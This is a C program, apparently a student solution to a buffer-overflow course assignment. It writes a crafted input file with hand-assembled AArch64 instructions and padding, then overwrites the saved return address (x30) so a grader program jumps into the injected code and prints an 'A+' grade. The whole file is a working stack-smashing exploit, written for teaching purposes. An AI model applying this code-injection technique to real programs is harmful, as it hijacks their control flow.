/*--------------------------------------------------------------------*/
/* createdataAplus.c                                                  */
/* Author: Vincent Liu, Rashmiya Hasan                                */
/*--------------------------------------------------------------------*/

#include <stdio.h>
#include "miniassembler.h"


int main() {
    FILE* psFile;
    unsigned int adrCode;
    unsigned int branchlinkCode;
    unsigned int branchCode;
    unsigned long targetAddr = 0x42006c;
    int buffer;
    char name[] = "Vince & Rash";
    char grade[] = "A+ is your grade.";

    psFile = fopen("dataAplus", "w");

    fwrite(&name, sizeof(char), sizeof name, psFile);
    fwrite(&grade, sizeof(char), sizeof grade, psFile);
    fputc('A', psFile);
    
    adrCode = MiniAssembler_adr(0, 0x420065, 0x420078);
    fwrite(&adrCode, sizeof(unsigned int), 1, psFile);

    branchlinkCode = MiniAssembler_bl(0x400670, 0x42007c);
    fwrite(&branchlinkCode, sizeof(unsigned int), 1, psFile);

    branchCode = MiniAssembler_b(0x4008b0, 0x420080);
    fwrite(&branchCode, sizeof(unsigned int), 1, psFile);

    for (buffer = 44; buffer < 48; buffer++) {
        fputc('A', psFile);
    }

    /*writes the new x30 address into the 48th byte*/
    fwrite(&targetAddr, sizeof(unsigned long), 1, psFile);

    fclose(psFile);

    return 0;
}